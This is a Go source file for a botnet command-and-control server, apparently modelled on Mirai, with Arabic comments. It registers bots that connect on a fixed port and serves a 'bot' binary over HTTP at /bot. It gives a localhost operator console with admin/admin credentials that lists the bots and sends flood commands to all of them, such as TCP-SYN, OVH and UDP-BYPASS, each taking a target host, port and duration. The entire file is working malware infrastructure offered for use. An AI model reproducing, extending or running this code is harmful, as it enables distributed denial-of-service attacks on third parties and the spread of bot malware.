package main

import (
	"bufio"
	"encoding/binary"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"
)

const (
	MAGIC   = 0xDEADC0DE
	PORT    = "30033"
	OP_PORT = "4445"
)

var (
	bots = make(map[string]net.Conn)
	mu   sync.Mutex
)

func handleBot(conn net.Conn, r *bufio.Reader) {
	defer conn.Close()
	hdr := make([]byte, 36)
	if _, err := r.Read(hdr); err != nil {
		return
	}
	if binary.BigEndian.Uint32(hdr) != MAGIC {
		return
	}

	id := string(hdr[4:36])
	mu.Lock()
	bots[id] = conn
	mu.Unlock()
	log.Printf("\033[92m[+] Bot connected:\033[0m %s", id)

	// إرسال Ping كل 30 ثانية عشان الاتصال ما ينفصل
	for {
		time.Sleep(30 * time.Second)
		ping := make([]byte, 5)
		binary.BigEndian.PutUint32(ping, MAGIC)
		ping[4] = 0x10
		if _, err := conn.Write(ping); err != nil {
			mu.Lock()
			delete(bots, id)
			mu.Unlock()
			log.Printf("\033[91m[-] Bot disconnected:\033[0m %s", id)
			return
		}
	}
}

func handleOperator(conn net.Conn, r *bufio.Reader) {
	defer conn.Close()
	w := bufio.NewWriter(conn)
	prompt := func(s string) {
		fmt.Fprint(w, s)
		w.Flush()
	}

	prompt("\033[36m=== MIRAI NEW C2 ===\033[0m\r\n")
	prompt("Username: ")
	user, _ := r.ReadString('\n')
	prompt("Password: ")
	pass, _ := r.ReadString('\n')

	if strings.TrimSpace(user) != "admin" || strings.TrimSpace(pass) != "admin" {
		prompt("\033[91mAccess Denied.\033[0m\r\n")
		return
	}

	prompt("\033[35mWelcome Admin.\033[0m\r\nType 'methods' to see attack options.\r\n")

	for {
		prompt("\033[36mmirai>\033[0m ")
		cmdStr, err := r.ReadString('\n')
		if err != nil {
			return
		}
		cmdStr = strings.TrimSpace(cmdStr)
		parts := strings.Fields(cmdStr)
		if len(parts) == 0 {
			continue
		}
		cmd := parts[0]

		if cmd == "exit" {
			return
		} else if cmd == "bots" {
			mu.Lock()
			prompt(fmt.Sprintf("\033[93mTotal Bots: %d\033[0m\r\n", len(bots)))
			for id := range bots {
				prompt(fmt.Sprintf("- %s\r\n", id))
			}
			mu.Unlock()
		} else if cmd == "methods" {
			prompt("\033[96mLayer 4:\033[0m\r\n")
			prompt("TCP\r\n___________________________________________\r\n")
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "TCP"))
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "TCP-SYN"))
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "OVH"))
			prompt("___________________________________________\r\n\r\nUDP\r\n___________________________________________\r\n")
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "UDP-BYPASS"))
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "UDP-BIG"))
			prompt(fmt.Sprintf("\033[92m%-15s\033[0m | <HOST> <PORT> <TIME>\r\n", "UDP-PPS"))
			prompt("___________________________________________\r\n")
		} else if len(parts) == 4 {
			method := strings.ToLower(parts[0])
			target := parts[1]
			port := parts[2]
			dur := parts[3]

			valid := false
			if method == "tcp" || method == "tcp-syn" || method == "ovh" || method == "udp-bypass" || method == "udp-big" || method == "udp-pps" {
				valid = true
			}

			if valid {
				mu.Lock()
				sent := 0
				for _, c := range bots {
					payload := fmt.Sprintf("%s %s %s %s", strings.ReplaceAll(method, "-", ""), target, port, dur)
					hdr := make([]byte, 5)
					binary.BigEndian.PutUint32(hdr, MAGIC)
					hdr[4] = 0x11
					c.Write(hdr)
					c.Write([]byte(payload))
					sent++
				}
				mu.Unlock()
				if sent > 0 {
					prompt(fmt.Sprintf("\033[92m[+] Attack %s sent to %d bots.\033[0m\r\n", method, sent))
				} else {
					prompt("\033[91m[-] No bots connected.\033[0m\r\n")
				}
			} else {
				prompt("\033[91m[-] Invalid method.\033[0m\r\n")
			}
		} else {
			prompt("\033[91m[-] Invalid command. Type 'methods' or 'bots'.\033[0m\r\n")
		}
	}
}

func handleConn(conn net.Conn) {
	r := bufio.NewReader(conn)

	peek, err := r.Peek(4)
	if err != nil {
		conn.Close()
		return
	}

	if binary.BigEndian.Uint32(peek) == MAGIC {
		handleBot(conn, r)
		return
	}

	if string(peek) == "GET " {
		req, err := http.ReadRequest(r)
		if err == nil {
			if req.URL.Path == "/bot" {
				f, err := os.Open("bot")
				if err == nil {
					conn.Write([]byte("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\r\n"))
					io.Copy(conn, f)
					f.Close()
				} else {
					conn.Write([]byte("HTTP/1.1 404 Not Found\r\n\r\n"))
				}
			} else {
				conn.Write([]byte("HTTP/1.1 404 Not Found\r\n\r\n"))
			}
		}
		conn.Close()
		return
	}

	handleOperator(conn, r)
}

func main() {
	log.SetFlags(0)

	// استقبال البوتات من الخارج (0.0.0.0)
	ln, err := net.Listen("tcp", "0.0.0.0:"+PORT)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("\033[96m[*] Bot & HTTP listener started on 0.0.0.0:%s\033[0m", PORT)

	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				continue
			}
			go handleConn(conn)
		}
	}()

	// التحكم (أنت) على 127.0.0.1 فقط
	opLn, err := net.Listen("tcp", "127.0.0.1:"+OP_PORT)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("\033[96m[*] Operator listener started on 127.0.0.1:%s\033[0m", OP_PORT)

	for {
		conn, err := opLn.Accept()
		if err != nil {
			continue
		}
		go handleOperator(conn, bufio.NewReader(conn))
	}
}